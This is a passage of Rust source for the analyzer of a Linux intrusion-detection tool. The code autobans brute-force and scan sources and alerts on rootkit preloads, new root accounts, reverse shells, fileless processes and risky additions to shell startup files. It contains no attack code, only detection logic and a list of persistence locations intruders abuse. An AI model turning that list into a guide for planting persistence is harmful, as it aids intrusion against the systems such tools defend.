//! Unprivileged analyzer: accepts the root collector (checked via the kernel), judges every record,
//! runs the alert tiers, digest and heartbeat, and keeps a small amount of state.

use std::collections::{BTreeMap, BTreeSet, HashMap, VecDeque};
use std::net::{IpAddr, ToSocketAddrs};
use std::os::unix::net::{UnixListener, UnixStream};
use std::path::PathBuf;
use std::sync::mpsc::{SyncSender, sync_channel};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};

use super::detect::{self, ExecWatch, Find};
use super::tiers::Tiers;
use crate::config::{Config, Secrets};
use crate::ipc::{self, Change, Minute, Msg, State};
use crate::sys;

// ---------- state ----------

pub struct Opts {
    pub socket: PathBuf,
    pub state: PathBuf,
    pub decoys: PathBuf,
    /// Watched credential and startup files (`homes::MAP`).
    pub homes: PathBuf,
    pub outbox: Option<PathBuf>,
    /// Responder socket.
    pub responder: PathBuf,
    /// Why the last good settings are in use, if they are.
    pub config_warning: Option<String>,
}

/// Persisted across restarts.
#[derive(Default, Serialize, Deserialize)]
struct Saved {
    ssh_ips: BTreeSet<String>,
    ssh_keys: BTreeSet<String>,
    outbound_known: BTreeSet<String>,
    outbound_since: i64,
    last_state: Option<State>,
    /// Addresses that logged in with a key: never banned.
    #[serde(default)]
    key_ips: BTreeSet<String>,
    /// uid-0 accounts besides root last seen in /etc/passwd (None: not checked yet). Only a new one
    /// is a break-in sign; an existing one is left to the audit.
    #[serde(default)]
    root_accounts: Option<BTreeSet<String>>,
    /// Audit sessions from remote logins that weren't an owner's key.
    #[serde(default)]
    untrusted_ses: BTreeSet<String>,
}

/// Store the current uid-0 accounts and return the ones not seen before (none on the first call).
fn new_roots(known: &mut Option<BTreeSet<String>>, now: Vec<String>) -> Vec<String> {
    let now: BTreeSet<String> = now.into_iter().collect();
    let new = known
        .as_ref()
        .map(|k| now.difference(k).cloned().collect())
        .unwrap_or_default();
    *known = Some(now);
    new
}

/// Recent events per address for one autoban kind: (when, port). Keeps only what the threshold
/// needs within `span`, for at most 10,000 addresses.
#[derive(Default)]
struct Window {
    by_ip: HashMap<String, VecDeque<(Instant, u16)>>,
}

impl Window {
    const MAX_ADDRS: usize = 10_000;

    fn add(
        &mut self,
        ip: &str,
        port: u16,
        span: Duration,
        keep: usize,
    ) -> &VecDeque<(Instant, u16)> {
        if !self.by_ip.contains_key(ip) && self.by_ip.len() >= Self::MAX_ADDRS {
            self.prune(span);
            if self.by_ip.len() >= Self::MAX_ADDRS
                && let Some(k) = self.by_ip.keys().next().cloned()
            {
                self.by_ip.remove(&k);
            }
        }
        let q = self.by_ip.entry(ip.to_string()).or_default();
        q.push_back((Instant::now(), port));
        while q.front().is_some_and(|(t, _)| t.elapsed() > span) || q.len() > keep.max(1) {
            q.pop_front();
        }
        q
    }

    fn forget(&mut self, ip: &str) {
        self.by_ip.remove(ip);
    }

    fn prune(&mut self, span: Duration) {
        self.by_ip
            .retain(|_, q| q.back().is_some_and(|(t, _)| t.elapsed() <= span));
    }
}

struct Analyzer {
    /// Owner-key logins of the last minute (account, address), and remote audit sessions waiting
    /// for one (account, address, session): either can arrive first.
    owner_logins: Vec<(String, String, Instant)>,
    pending_ses: Vec<(String, String, String, Instant)>,
    cfg: Config,
    dir: PathBuf,
    tiers: Tiers,
    exec: ExecWatch,
    /// The made-up account name planted in decoy files.
    decoy_login: Option<String>,
    saved: Saved,
    key_names: BTreeMap<String, String>,
    usb: String,
    /// interface -> last 61 (rx, tx) samples
    net: HashMap<String, VecDeque<(u64, u64)>>,
    disk: VecDeque<u64>,
    busy_minutes: u32,
    low_mem_minutes: u32,
    cool: HashMap<String, Instant>,
    last_msg: Instant,
    silent_alerted: bool,
    last_heartbeat: Option<Instant>,
    ssh_fails: u64,
    blocked: u64,
    responder: PathBuf,
    fail2ban: bool,
    /// (when, addr) SSH failures, (when, addr, port) firewall blocks, (when, addr) web probes
    ssh_window: Window,
    block_window: Window,
    web_window: Window,
    /// Collector's dropped-message count last seen.
    dropped: u64,
    /// First step of two-step SSH logins: (addr, port) -> (key, when).
    partial: HashMap<(String, u16), (String, Instant)>,
    /// Why saved.json couldn't be used, reported once at start.
    saved_warning: Option<String>,
    /// Resolved addresses of servers this machine depends on: never banned.
    protected: Arc<Mutex<BTreeMap<IpAddr, &'static str>>>,
}

// ---------- protected hosts ----------

/// Host and port from a URL, `host:port`, `[v6]:port` or a bare host.
fn host_port(s: &str, default_port: u16) -> Option<(String, u16)> {
    let s = s.trim();
    let rest = s.split_once("://").map_or(s, |(_, r)| r);
    let auth = rest.split(['/', '?', '#']).next().unwrap_or("");
    let auth = auth.rsplit_once('@').map_or(auth, |(_, h)| h);
    if auth.is_empty() {
        return None;
    }
    if let Some(v6) = auth.strip_prefix('[') {
        let (h, tail) = v6.split_once(']')?;
        let port = tail
            .strip_prefix(':')
            .and_then(|p| p.parse().ok())
            .unwrap_or(default_port);
        return Some((h.to_string(), port));
    }
    if auth.parse::<IpAddr>().is_ok() {
        return Some((auth.to_string(), default_port));
    }
    match auth.rsplit_once(':') {
        Some((h, p)) => Some((h.to_string(), p.parse().ok()?)),
        None => Some((auth.to_string(), default_port)),
    }
}

/// Servers this machine talks to (mail, heartbeat, log server) and scan targets; banning them would
/// cut off alerts or the scan. Resolved now and hourly; addresses are only ever added.
fn watch_protected(cfg: &Config) -> Arc<Mutex<BTreeMap<IpAddr, &'static str>>> {
    let mut hosts: Vec<(String, u16, &'static str)> = vec![];
    let mut add = |s: &str, port: u16, why: &'static str| {
        if let Some((h, p)) = host_port(s, port) {
            hosts.push((h, p, why));
        }
    };
    add(&cfg.mail.smtp_url, 465, "the mail server");
    add(&cfg.heartbeat.url, 443, "the silence alarm");
    add(&cfg.heartbeat.audit_url, 443, "the silence alarm");
    add(&cfg.remote_syslog.target, 6514, "the log server");
    add(&cfg.ntfy.url, 443, "the ntfy server (alerts)");
    add(&cfg.webhook.url, 443, "the webhook server (alerts)");
    for t in &cfg.scan.outside_targets {
        add(t, 22, "one of your machines (outside_targets)");
    }
    let shared = Arc::new(Mutex::new(BTreeMap::new()));
    if hosts.is_empty() {
        return shared;
    }
    let out = shared.clone();
    let _ = std::thread::Builder::new()
        .name("protected".into())
        .spawn(move || {
            loop {
                for (h, p, why) in &hosts {
                    if let Ok(addrs) = (h.as_str(), *p).to_socket_addrs() {
                        let mut m = out.lock().unwrap_or_else(|e| e.into_inner());
                        for a in addrs {
                            if m.len() < 1024 {
                                m.insert(a.ip().to_canonical(), *why);
                            }
                        }
                    }
                }
                std::thread::sleep(Duration::from_secs(3600));
            }
        });
    shared
}

// ---------- main loop and socket ----------

/// Run saved logs through the rules, offline: nothing is sent and nothing acts. What would be
/// emailed and what would only reach the digest, by kind. `audit`: auditd lines; `journal`:
/// `journalctl -o json` lines. Agent tags are added live by the collector, so a saved log's
/// commands count as their account's, not an agent's.
pub fn replay(cfg: Config, audit: &str, journal: &str) -> Result<String> {
    let dir = std::env::temp_dir().join(format!("pahara-replay-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("out"))?;
    let profile = if cfg.workstation() {
        "workstation"
    } else {
        "server"
    };
    let mut a = Analyzer::new(
        cfg,
        None,
        &Opts {
            socket: dir.join("sock"),
            state: dir.clone(),
            decoys: dir.join("decoys"),
            homes: dir.join("homes.map"),
            outbox: Some(dir.join("out")),
            responder: dir.join("no-responder"),
            config_warning: None,
        },
    );
    let (mut na, mut nj) = (0, 0);
    for l in audit.lines() {
        a.handle(Msg::Audit { line: l.into() });
        na += 1;
    }
    for l in journal.lines() {
        a.handle(Msg::Journal { line: l.into() });
        nj += 1;
    }
    let log = std::fs::read_to_string(dir.join("events.log")).unwrap_or_default();
    let _ = std::fs::remove_dir_all(&dir);
    let mut emailed: BTreeMap<String, (usize, String)> = BTreeMap::new();
    let mut noted: BTreeMap<String, usize> = BTreeMap::new();
    for l in log.lines() {
        // "date time+zone  TAG  text"
        let after = l.splitn(3, ' ').nth(2).unwrap_or("").trim_start();
        let (tag, rest) = after.split_once(' ').unwrap_or((after, ""));
        let rest = rest.trim();
        if tag == "ALERT" {
            let (cat, text) = rest.split_once(": ").unwrap_or(("", rest));
            let title = if cat.contains('[') {
                rest.to_string() // a break-in sign's subject
            } else {
                super::explain::explain(cat, text).title
            };
            let e = emailed
                .entry(title)
                .or_insert((0, text.chars().take(160).collect()));
            e.0 += 1;
        } else if !tag.is_empty() && tag != "mail" {
            *noted.entry(tag.to_string()).or_default() += 1;
        }
    }
    let total: usize = emailed.values().map(|v| v.0).sum();
    let mut o = format!(
        "Replayed {na} audit lines and {nj} journal lines as a {profile}.\nEmailed alerts: {total}   Digest notes: {}\n",
        noted.values().sum::<usize>()
    );
    let mut by: Vec<_> = emailed.into_iter().collect();
    by.sort_by_key(|x| std::cmp::Reverse(x.1.0));
    if !by.is_empty() {
        o += "\nEmailed, by kind (count, example)\n";
        for (title, (n, ex)) in by {
            o += &format!("{n:>6}  {title}\n        {ex}\n");
        }
    }
    if !noted.is_empty() {
        o += "\nDigest notes, by category\n";
        for (c, n) in noted {
            o += &format!("{n:>6}  {c}\n");
        }
    }
    Ok(o)
}

pub fn run_analyzer(cfg: Config, secrets: Option<Secrets>, o: Opts) -> Result<()> {
    std::fs::create_dir_all(&o.state)?;
    let _ = std::fs::remove_file(&o.socket);
    if let Some(d) = o.socket.parent() {
        let _ = std::fs::create_dir_all(d);
    }
    // sandbox before reading any untrusted byte or starting threads
    let mut writable = vec![
        o.state.clone(),
        o.socket.parent().map(PathBuf::from).unwrap_or_default(),
    ];
    if let Some(out) = &o.outbox {
        let _ = std::fs::create_dir_all(out);
        writable.push(out.clone());
    }
    eprintln!("{}", crate::sandbox::analyzer_with(&writable, &o.decoys));
    let listener = UnixListener::bind(&o.socket)
        .with_context(|| format!("listening on {}", o.socket.display()))?;
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&o.socket, std::fs::Permissions::from_mode(0o600))?;
    // small and bounded: messages can be 1 MiB and memory is capped. If the analyzer falls behind,
    // the collector waits (its queue is bounded and drops are reported).
    let (tx, rx) = sync_channel::<Msg>(32);
    std::thread::spawn(move || accept(listener, tx));

    let _ = std::fs::create_dir_all(o.state.join("spool"));
    let mut a = Analyzer::new(cfg, secrets, &o);
    a.tiers.note("system", "pahara analyzer started");
    if let Some(w) = &o.config_warning {
        a.tiers.alert(
            "system",
            &format!("the settings file has an error, so the last good settings are in use until it is fixed (sudo pahara check-config): {w}"),
        );
    }
    if let Some(w) = a.saved_warning.take() {
        a.tiers.alert("system", &w);
    }
    {
        // changes while the watch was down are reported, not acted on
        let first = a.saved.root_accounts.is_none();
        let now = sys::second_roots(&sys::read("/etc/passwd").unwrap_or_default());
        let new = new_roots(&mut a.saved.root_accounts, now.clone());
        a.save();
        if first && !now.is_empty() {
            a.tiers.alert("account", &format!("this machine has a second root account (uid 0): {}; the audit reports it, and only a new one would set off a response", now.join(" ")));
        } else if !new.is_empty() {
            a.tiers.alert(
                "account",
                &format!(
                    "a second root account (uid 0) appeared while the watch was not running: {}",
                    new.join(" ")
                ),
            );
        }
    }
    loop {
        match rx.recv_timeout(Duration::from_secs(5)) {
            Ok(m) => {
                // alive = facts keep arriving every minute, not just a connection
                if matches!(m, Msg::Facts { .. }) {
                    if a.silent_alerted {
                        a.tiers.note("system", "the collector is sending again");
                    }
                    a.last_msg = Instant::now();
                    a.silent_alerted = false;
                }
                a.handle(m);
            }
            Err(std::sync::mpsc::RecvTimeoutError::Timeout) => {}
            Err(_) => return Ok(()),
        }
        a.tick();
    }
}

/// Only root (the collector) may send; our own uid too, for tests.
fn accept(l: UnixListener, tx: SyncSender<Msg>) {
    let me = crate::fsutil::euid().unwrap_or(u32::MAX);
    for s in l.incoming().flatten() {
        let ok = ipc::peer_uid(&s).is_ok_and(|u| u == 0 || u == me);
        if !ok {
            continue; // dropped: not the collector
        }
        let tx = tx.clone();
        std::thread::spawn(move || reader(s, tx));
    }
}

fn reader(mut s: UnixStream, tx: SyncSender<Msg>) {
    while let Ok(Some(m)) = ipc::read(&mut s) {
        if tx.send(m).is_err() {
            return;
        }
    }
}

impl Analyzer {
    fn new(cfg: Config, secrets: Option<Secrets>, o: &Opts) -> Self {
        // learned state is set aside if unreadable, never silently replaced
        let path = o.state.join("saved.json");
        let mut saved_warning = None;
        let saved: Saved = match std::fs::metadata(&path) {
            Err(_) => Saved::default(),
            Ok(_) => match sys::read_capped(&path, 64 << 20).map(|t| serde_json::from_str(&t)) {
                Some(Ok(s)) => s,
                other => {
                    let aside = o.state.join(format!(
                        "saved.json.unreadable-{}",
                        jiff::Timestamp::now().as_second()
                    ));
                    let _ = std::fs::rename(&path, &aside);
                    saved_warning = Some(format!(
                        "what the watch had learned could not be read ({}); it was set aside as {} and learning starts again, so expect 'new address/key' alerts",
                        match other {
                            Some(Err(e)) => e.to_string(),
                            _ => "unreadable".into(),
                        },
                        aside.display()
                    ));
                    Saved::default()
                }
            },
        };
        let mut exec = ExecWatch::default();
        exec.decoy_ignore = cfg.decoys.ignore_exe.clone();
        exec.credential_readers = cfg.agents.credential_readers.clone();
        exec.service_users = cfg.alerts.service_users.clone();
        exec.home_files = crate::homes::read_map(&o.homes)
            .into_iter()
            .map(|(k, _, p)| (k, p))
            .collect();
        exec.home_map = Some(o.homes.clone());
        for (key, uid, path) in crate::decoys::read_map(&o.decoys) {
            exec.decoy_owner.insert(key.clone(), uid);
            exec.decoys.insert(key, path);
        }
        exec.self_exe = std::env::current_exe()
            .ok()
            .map(|p| p.display().to_string());
        exec.users = users();
        exec.homes = homes();
        exec.owners = cfg.owners.iter().map(|o| o.user.clone()).collect();
        exec.workstation = cfg.workstation();
        exec.agent_users = sys::login_users()
            .into_iter()
            .filter(|u| cfg.agents.users.contains(&u.0))
            .map(|u| (u.0, u.2))
            .collect();
        let protected = watch_protected(&cfg);
        exec.untrusted_ses = saved.untrusted_ses.clone();
        Self {
            owner_logins: vec![],
            pending_ses: vec![],
            protected,
            dropped: 0,
            saved_warning,
            partial: HashMap::new(),
            tiers: Tiers::new(&o.state, cfg.clone(), secrets, o.outbox.clone()),
            cfg,
            dir: o.state.clone(),
            exec,
            decoy_login: crate::decoys::read_login(&o.decoys),
            saved,
            key_names: BTreeMap::new(),
            usb: String::new(),
            net: HashMap::new(),
            disk: VecDeque::new(),
            busy_minutes: 0,
            low_mem_minutes: 0,
            cool: HashMap::new(),
            last_msg: Instant::now(),
            silent_alerted: false,
            last_heartbeat: None,
            ssh_fails: 0,
            blocked: 0,
            responder: o.responder.clone(),
            fail2ban: false,
            ssh_window: Window::default(),
            block_window: Window::default(),
            web_window: Window::default(),
        }
    }

    fn save(&self) {
        if let Ok(t) = serde_json::to_string(&self.saved) {
            let _ = crate::fsutil::write_atomic(&self.dir.join("saved.json"), t.as_bytes(), 0o600);
        }
    }

    /// true at most once per `secs` for this key.
    fn cool(&mut self, key: &str, secs: u64) -> bool {
        if self
            .cool
            .get(key)
            .is_some_and(|t| t.elapsed() < Duration::from_secs(secs))
        {
            return false;
        }
        self.cool.insert(key.into(), Instant::now());
        true
    }

    // ---------- routing ----------

    fn handle(&mut self, m: Msg) {
        let finds = match m {
            Msg::Hello { .. } => vec![],
            Msg::Journal { line } => match detect::journal_entry(&line) {
                Some(e) => {
                    if let Some(ip) = self
                        .decoy_login
                        .as_deref()
                        .and_then(|n| detect::decoy_login(&e, n))
                    {
                        self.decoy_login_tried(&ip);
                    }
                    detect::journal_checked(&e)
                }
                None => vec![],
            },
            Msg::Kernel { line } => detect::journal_fields(&line)
                .map(|(_, msg)| detect::kernel(&msg, &mut self.usb, self.cfg.usb.alerts))
                .unwrap_or_default(),
            Msg::Audit { line } if line.starts_with("type=USER_LOGIN") => {
                self.user_login(&line);
                vec![]
            }
            Msg::Audit { line } => self.exec.feed(&line),
            Msg::Package { line } => detect::package(&line),
            Msg::Docker { line } => {
                self.learn_container(&line);
                detect::docker(&line)
            }
            Msg::Web { line } => {
                if let Some(ip) = detect::web_probe(&line) {
                    let need = self.cfg.autoban.web_hits.max(1);
                    let n = self
                        .web_window
                        .add(&ip, 0, Duration::from_secs(600), need as usize)
                        .len() as u32;
                    if n >= need {
                        self.ban(
                            &ip,
                            format!("{n} web attack probes in 10 min"),
                            crate::respond::Scope::Web,
                        );
                    }
                }
                vec![]
            }
            Msg::FileChanged {
                path,
                change,
                diff,
                secret,
            } => self.file(&path, change, &diff, secret),
            Msg::Facts { minute, state } => {
                let mut f = self.minute(&minute);
                if let Some(s) = state {
                    f.extend(self.state(*s));
                }
                f
            }
        };
        for f in finds {
            self.act(f);
        }
    }

    fn act(&mut self, f: Find) {
        match f {
            Find::Alert { cat, text } => self.tiers.alert(cat, &text),
            Find::Note { cat, text } => self.tiers.note(cat, &text),
            Find::High {
                kind,
                pid,
                parent,
                exe,
                text,
            } => self.respond(kind, pid, parent, &exe, &text),
            Find::Agent {
                tool,
                agent_pid,
                pid,
                text,
                verdict,
                guesses,
            } => self.agent(&tool, agent_pid, pid, &text, verdict, guesses),
            Find::SshFail { ip } => {
                self.ssh_fails += 1;
                // with fail2ban running, SSH guessing is left to it
                if !self.fail2ban {
                    let need = self.cfg.autoban.ssh_fails.max(1);
                    let n = self
                        .ssh_window
                        .add(&ip, 0, Duration::from_secs(600), need as usize)
                        .len() as u32;
                    if n >= need {
                        self.ban(
                            &ip,
                            format!("{n} failed SSH logins in 10 min"),
                            crate::respond::Scope::Ssh,
                        );
                    }
                }
            }
            Find::Blocked { ip, port } => {
                self.blocked += 1;
                let need = self.cfg.autoban.scan_ports.max(1) as usize;
                let ports: BTreeSet<u16> = self
                    .block_window
                    .add(&ip, port, Duration::from_secs(120), need * 4)
                    .iter()
                    .map(|(_, p)| *p)
                    .collect();
                if ports.len() >= need {
                    self.ban(
                        &ip,
                        format!("port scan ({} ports in 2 min)", ports.len()),
                        crate::respond::Scope::All,
                    );
                }
            }
            Find::Partial {
                ip,
                port,
                fingerprint,
            } => {
                self.partial
                    .retain(|_, (_, t)| t.elapsed() < Duration::from_secs(300));
                if self.partial.len() < 1000 {
                    self.partial
                        .insert((ip, port), (fingerprint, Instant::now()));
                }
            }
            Find::Login {
                user,
                ip,
                port,
                method,
                fingerprint,
            } => {
                // two-step login: the key is on the "Partial" line of the same connection
                let (method, fingerprint) = match self.partial.remove(&(ip.clone(), port)) {
                    Some((fp, _)) if fingerprint.is_empty() => (format!("publickey+{method}"), fp),
                    _ => (method, fingerprint),
                };
                let name = self
                    .key_names
                    .get(&fingerprint)
                    .cloned()
                    .unwrap_or_else(|| format!("key {fingerprint}"));
                let keyless = fingerprint.is_empty();
                let mut new = vec![];
                if !self.saved.ssh_ips.contains(&ip) {
                    new.push("new address");
                    if self.saved.ssh_ips.len() < 4096 {
                        self.saved.ssh_ips.insert(ip.clone());
                    }
                }
                if method.starts_with("publickey") && self.saved.key_ips.len() < 4096 {
                    self.saved.key_ips.insert(ip.clone());
                }
                if !fingerprint.is_empty() && !self.saved.ssh_keys.contains(&fingerprint) {
                    new.push("new key");
                    if self.saved.ssh_keys.len() < 4096 {
                        self.saved.ssh_keys.insert(fingerprint.clone());
                    }
                }
                self.save();
                // password logins have no key to name
                let text = if keyless {
                    format!("{user} from {ip} with {method}")
                } else {
                    format!("{user} from {ip} with {name}")
                };
                // with owners set, a key on an owner's account must be one of the owners' keys; the
                // address proves nothing (shared IPv4), so a known key from a new address is a note
                let by_key = method.starts_with("publickey");
                if !self.cfg.owners.is_empty() && by_key && user != "root" {
                    if let Some(o) = self.cfg.owner_of_key(&fingerprint).map(|o| o.user.clone()) {
                        self.owner_login(&user, &ip);
                        let text = format!(
                            "{text} ({o}'s key{})",
                            if new.contains(&"new address") {
                                ", new address"
                            } else {
                                ""
                            }
                        );
                        if self.cfg.alerts.known_login_alert {
                            self.tiers.alert("login", &format!("login: {text}"));
                        } else {
                            self.tiers.note("login", &text);
                        }
                        return;
                    }
                    if self.cfg.is_owner_account(&user) {
                        self.tiers.alert(
                            "login",
                            &format!(
                                "UNKNOWN KEY on an owner's account: {text} (not in [[owner]] keys)"
                            ),
                        );
                        return;
                    }
                }
                if !new.is_empty() || !method.starts_with("publickey") || user == "root" {
                    let mut why = new.join(", ");
                    if !method.starts_with("publickey") {
                        why = format!("{why}{}{method}", if why.is_empty() { "" } else { ", " });
                    }
                    self.tiers
                        .alert("login", &format!("NEW LOGIN ({why}): {text}"));
                } else if self.cfg.alerts.known_login_alert {
                    self.tiers.alert("login", &format!("login: {text}"));
                } else {
                    self.tiers.note("login", &text);
                }
            }
        }
    }

    // ---------- inputs: files, facts, connections, state ----------

    fn file(&mut self, path: &str, change: Change, diff: &[String], secret: bool) -> Vec<Find> {
        let what = match change {
            Change::New => "new file",
            Change::Changed => "changed",
            Change::Removed => "removed",
        };
        if path == "/etc/ld.so.preload"
            && change != Change::Removed
            && diff.iter().any(|l| l.starts_with('+') && l.len() > 1)
        {
            return vec![Find::High {
                kind: "rootkit",
                pid: None,
                parent: None,
                exe: String::new(),
                text: format!("/etc/ld.so.preload was set: {}", diff.join(" ")),
            }];
        }
        // a shell startup file in a home: who wrote it comes from its audit watch; the change
        // itself is a note, unless what it now runs is how intruders come back
        let startup = [
            "/.bashrc",
            "/.bash_profile",
            "/.bash_login",
            "/.profile",
            "/.zshrc",
            "/.zprofile",
            "/.zshenv",
            "/.ssh/config",
            "/.ssh/rc",
        ];
        if startup.iter().any(|f| path.ends_with(f))
            && self
                .exec
                .homes
                .iter()
                .any(|h| path.starts_with(&format!("{h}/")))
        {
            let bad: Vec<&String> = diff
                .iter()
                .filter(|l| l.starts_with('+') && STARTUP_DANGER.is_match(l))
                .collect();
            let body = format!("{what}: {path}\n      {}", diff.join("\n      "));
            return vec![if bad.is_empty() {
                Find::Note {
                    cat: "change",
                    text: body,
                }
            } else {
                Find::Alert {
                    cat: "attack",
                    text: format!(
                        "STARTUP FILE NOW RUNS SOMETHING RISKY at every login: {path}: {}",
                        bad.iter()
                            .map(|l| l.as_str())
                            .collect::<Vec<_>>()
                            .join(" | ")
                    ),
                }
            }];
        }
        if path == "/etc/passwd" {
            self.exec.users = users();
            self.exec.homes = homes();
            let new = new_roots(
                &mut self.saved.root_accounts,
                sys::second_roots(&sys::read("/etc/passwd").unwrap_or_default()),
            );
            self.save();
            if !new.is_empty() {
                return vec![Find::High {
                    kind: "account",
                    pid: None,
                    parent: None,
                    exe: String::new(),
                    text: format!("a new second root account (uid 0): {}", new.join(" ")),
                }];
            }
        }
        let body = if secret {
            format!("{what}: {path} (contents not shown)")
        } else if diff.is_empty() {
            format!("{what}: {path}")
        } else {
            format!("{what}: {path}\n      {}", diff.join("\n      "))
        };
        // every watched file matters, removals too (deleting a key file can be covering tracks); a
        // package update is one batched email
        vec![Find::Alert {
            cat: "change",
            text: body,
        }]
    }

    fn minute(&mut self, m: &Minute) -> Vec<Find> {
        let th = self.cfg.thresholds.clone();
        let mut out = vec![];
        if m.dropped > self.dropped {
            if self.cool("dropped", 3600) {
                out.push(Find::Alert {
                    cat: "system",
                    text: format!(
                        "the collector had to drop {} messages (a flood of log lines, or one too large): some events were not checked",
                        m.dropped - self.dropped
                    ),
                });
            }
            self.dropped = m.dropped;
        } else if m.dropped < self.dropped {
            self.dropped = m.dropped; // the collector restarted
        }
        for (iface, rx, tx) in &m.net {
            let q = self.net.entry(iface.clone()).or_default();
            q.push_back((*rx, *tx));
            while q.len() > 61 {
                q.pop_front();
            }
            if q.len() == 61 {
                let (r0, t0) = q[0];
                let (up, down) = (tx.saturating_sub(t0) >> 20, rx.saturating_sub(r0) >> 20);
                if up >= th.net_tx_mb_hour && self.cool(&format!("tx.{iface}"), 3600) {
                    let top: Vec<String> = m
                        .conns
                        .iter()
                        .take(5)
                        .map(|(l, r, p, prog)| format!("{prog} {l} -> {r}:{p}"))
                        .collect();
                    out.push(Find::Alert { cat: "network", text: format!("LARGE UPLOAD: {up} MB sent out on {iface} in the last hour. Connections now: {}", top.join("; ")) });
                }
                if down >= th.net_rx_mb_hour && self.cool(&format!("rx.{iface}"), 3600) {
                    out.push(Find::Note {
                        cat: "resource",
                        text: format!(
                            "large download: {down} MB received on {iface} in the last hour"
                        ),
                    });
                }
            }
        }
        if m.load1 > f64::from(m.cores) * 1.5 {
            self.busy_minutes += 1;
        } else {
            self.busy_minutes = 0;
        }
        if self.busy_minutes >= th.load_minutes && self.cool("load", 3600) {
            out.push(Find::Note {
                cat: "resource",
                text: format!(
                    "busy for {} minutes (load {} on {} cores)",
                    self.busy_minutes, m.load1, m.cores
                ),
            });
        }
        for p in &m.hot {
            if self.cool(&format!("cpu.{}", p.pid), 86_400) {
                out.push(Find::Note {
                    cat: "resource",
                    text: format!(
                        "one program has used {:.0}% CPU for {} minutes: {} (pid {}, {}){} {}",
                        p.pcpu,
                        p.minutes,
                        p.exe,
                        p.pid,
                        p.user,
                        self.exec.inside(Some(&p.container)),
                        p.cmd
                    ),
                });
            }
        }
        if m.mem_total_kb > 0 && m.mem_avail_kb * 100 / m.mem_total_kb < 5 {
            self.low_mem_minutes += 1;
        } else {
            self.low_mem_minutes = 0;
        }
        if self.low_mem_minutes >= 5 && self.cool("mem", 3600) {
            out.push(Find::Note {
                cat: "resource",
                text: format!(
                    "memory nearly full for {} minutes ({} MB free)",
                    self.low_mem_minutes,
                    m.mem_avail_kb / 1024
                ),
            });
        }
        if m.disk_pct >= th.disk_pct && self.cool("disk", 21_600) {
            out.push(Find::Note {
                cat: "resource",
                text: format!("disk / is {}% full", m.disk_pct),
            });
        }
        self.disk.push_back(m.disk_used_gb);
        while self.disk.len() > 61 {
            self.disk.pop_front();
        }
        if self.disk.len() == 61
            && m.disk_used_gb.saturating_sub(self.disk[0]) >= th.disk_grow_gb_hour
            && self.cool("diskgrow", 3600)
        {
            out.push(Find::Note {
                cat: "resource",
                text: format!(
                    "disk / grew {} GB in the last hour",
                    m.disk_used_gb - self.disk[0]
                ),
            });
        }
        for (l, r, port, prog) in &m.conns {
            if th.suspect_ports.contains(port) && self.cool(&format!("port.{r}:{port}"), 86_400) {
                out.push(Find::Alert {
                    cat: "network",
                    text: format!("CONNECTION TO AN ATTACKER/MINER PORT: {prog} {l} -> {r}:{port}"),
                });
            }
        }
        if m.exe_unreadable > 0 && self.cool("exe_unreadable", 86_400) {
            out.push(Find::Alert {
                cat: "system",
                text: format!(
                    "the collector cannot see which program {} processes run (it lacks CAP_SYS_PTRACE: start it through its systemd unit); programs from temp folders among them go unseen",
                    m.exe_unreadable
                ),
            });
        }
        // on a workstation, owners' and containers' temp programs (builds, test runners) are notes
        let quiet: Vec<bool> = m
            .temp_exes
            .iter()
            .map(|p| {
                self.cfg.workstation()
                    && (!p.container.is_empty() || self.cfg.is_owner_account(&p.user))
            })
            .collect();
        let all_quiet = quiet.iter().all(|q| *q);
        if m.temp_more > 0 && !all_quiet && self.cool("temp_more", 3600) {
            // "system" is always emailed, not crowded out by the flood itself
            out.push(Find::Alert {
                cat: "system",
                text: format!(
                    "{} programs are running from temp folders (only the first {} are listed): that many is itself a warning sign",
                    m.temp_exes.len() as u32 + m.temp_more,
                    m.temp_exes.len()
                ),
            });
        }
        for (p, quiet) in m.temp_exes.iter().zip(quiet) {
            if self.cool(&format!("tmp.{}", p.pid), 86_400) {
                let text = format!(
                    "PROGRAM RUNNING FROM A TEMP FOLDER{}: pid {} {} {}",
                    self.exec.inside(Some(&p.container)),
                    p.pid,
                    p.exe,
                    p.cmd
                );
                out.push(if quiet {
                    Find::Note {
                        cat: "process",
                        text,
                    }
                } else {
                    Find::Alert {
                        cat: "process",
                        text,
                    }
                });
            }
        }
        // never quieter, on any profile
        for p in &m.fileless {
            if self.cool(&format!("fileless.{}", p.pid), 86_400) {
                out.push(Find::Alert {
                    cat: "attack",
                    text: format!(
                        "PROGRAM RUNNING WITHOUT A FILE{}: pid {} {} as {} ({}): {}",
                        self.exec.inside(Some(&p.container)),
                        p.pid,
                        p.exe,
                        p.user,
                        if p.exe.starts_with("/memfd:") {
                            "loaded straight into memory"
                        } else {
                            "its file was deleted"
                        },
                        p.cmd
                    ),
                });
            }
        }
        for (p, remote, outbound) in &m.socket_shells {
            if !self.cool(&format!("sockshell.{}", p.pid), 86_400) {
                continue;
            }
            let text = format!(
                "{}{}: pid {} {} as {}, connected to {remote}: {}",
                if *outbound {
                    "REVERSE SHELL (a shell driven over a connection it made)"
                } else {
                    "SHELL ON A NETWORK CONNECTION (a bind shell or an inetd-style service)"
                },
                self.exec.inside(Some(&p.container)),
                p.pid,
                p.exe,
                p.user,
                p.cmd
            );
            // a root reverse shell on the host is a break-in sign; anyone else's (a web app's
            // account, another user) is an alert, since nothing a normal user does may cut the
            // machine off; inside a container it concerns the container
            out.push(if *outbound && p.container.is_empty() && p.user == "root" {
                Find::High {
                    kind: "reverse shell",
                    pid: Some(p.pid),
                    parent: None,
                    exe: p.exe.clone(),
                    text,
                }
            } else {
                Find::Alert {
                    cat: "attack",
                    text,
                }
            });
        }
        if m.proc_reads_stuck && self.cool("proc_reads_stuck", 3600) {
            out.push(Find::Alert {
                cat: "system",
                text: "the collector stopped reading command lines and environments: 8 reads of process memory never returned (a process backing its memory with a stalled FUSE file can do this on purpose); agents may go unrecognised until they return".into(),
            });
        }
        out.extend(self.outbound(&m.conns));
        out
    }

    fn outbound(&mut self, conns: &[(String, String, u16, String)]) -> Vec<Find> {
        if !self.cfg.outbound.enabled {
            return vec![];
        }
        let now = jiff::Timestamp::now().as_second();
        if self.saved.outbound_since == 0 {
            self.saved.outbound_since = now;
        }
        let learning =
            now - self.saved.outbound_since < i64::from(self.cfg.outbound.learn_days) * 86_400;
        let mut out = vec![];
